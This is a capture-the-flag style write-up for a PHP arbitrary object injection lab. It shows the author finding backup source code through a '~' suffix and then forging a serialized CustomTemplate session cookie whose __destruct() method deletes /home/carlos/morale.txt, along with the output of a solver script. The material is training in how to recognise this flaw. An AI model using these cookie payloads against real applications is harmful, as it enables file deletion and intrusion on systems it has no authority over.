# Lab: Arbitrary object injection in PHP

### Instructions

This lab uses a serialization-based session mechanism and is vulnerable to arbitrary object injection as a result. To solve the lab, create and inject a malicious serialized object to delete the `morale.txt` file from Carlos's home directory. You will need to obtain source code access to solve this lab.

You can log in to your own account using the following credentials: `wiener:peter` 

Hint:

You can sometimes read source code by appending a tilde (`~`) to a filename to retrieve an editor-generated backup file. 

### Solution

Logging into the app with the provided credentials we are assigned a cookie which decodes to:

```
O:4:"User":2:{s:8:"username";s:6:"wiener";s:12:"access_token";s:32:"hsi0yy80acbkl7nq7ytn1pzzauzzfzp5";}
```

In the page source of My ACcount we find a comment in the HTML:

```html
<!-- TODO: Refactor once /libs/CustomTemplate.php is updated -->
```

Navigating to `https://0ad900c80362aa1b81132ffa00bd00b5.web-security-academy.net/libs/CustomTemplate.php` returns an empty page, but appending the `~` character allows us to view the code:

`https://0ad900c80362aa1b81132ffa00bd00b5.web-security-academy.net/libs/CustomTemplate.php~`:

```php
<?php

class CustomTemplate {
    private $template_file_path;
    private $lock_file_path;

    public function __construct($template_file_path) {
        $this->template_file_path = $template_file_path;
        $this->lock_file_path = $template_file_path . ".lock";
    }

    private function isTemplateLocked() {
        return file_exists($this->lock_file_path);
    }

    public function getTemplate() {
        return file_get_contents($this->template_file_path);
    }

    public function saveTemplate($template) {
        if (!isTemplateLocked()) {
            if (file_put_contents($this->lock_file_path, "") === false) {
                throw new Exception("Could not write to " . $this->lock_file_path);
            }
            if (file_put_contents($this->template_file_path, $template) === false) {
                throw new Exception("Could not write to " . $this->template_file_path);
            }
        }
    }

    function __destruct() {
        // Carlos thought this would be a good idea
        if (file_exists($this->lock_file_path)) {
            unlink($this->lock_file_path);
        }
    }
}

?>
```

This delete function is especially interesting:

```php
    function __destruct() {
        // Carlos thought this would be a good idea
        if (file_exists($this->lock_file_path)) {
            unlink($this->lock_file_path);
        }
    }
```

Here we see the PHP magic method `__destruct()` checking whether a file exists at the location stored in `$this->lock_file_path`. If it does, it deletes the file using `unlink()`.

The interesting part is that the file path isn't hardcoded. It comes from a property of the CustomTemplate object.

If we can control the properties of this object through PHP deserialization, we can potentially control which file gets deleted.

PHP automatically calls `__destruct()` when the object is destroyed, meaning we don't need to call the function ourselves.

We can take advantage of this behavior to make the destructor attempt to delete Carlos's `morale.txt` file.

Let's modify our cookie to:

```
O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}
```

We can base64 and URL encode it and update the `session` cookie, which solves the lab.

### Python Solution

See `deserialization_04.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Insecure_Deserialization/Deserialization_04_arbitrary_object_injection_in_php]
└─$ python deserialization_04.py https://0a7a00b103fc8f2d834a155e001b004b.web-security-academy.net/
[+] Logged in as wiener
[+] Decoded cookie:
b'O:4:"User":2:{s:8:"username";s:6:"wiener";s:12:"access_token";s:32:"xndbajxhjxyl2jng2yl5q9j20puzf4z2";}'
[+] Found serialized object in cookie 'session'
[+] Session cookie updated
[+] Tampered cookie set (lock_file_path -> /home/carlos/morale.txt)
[+] Lab solved!
```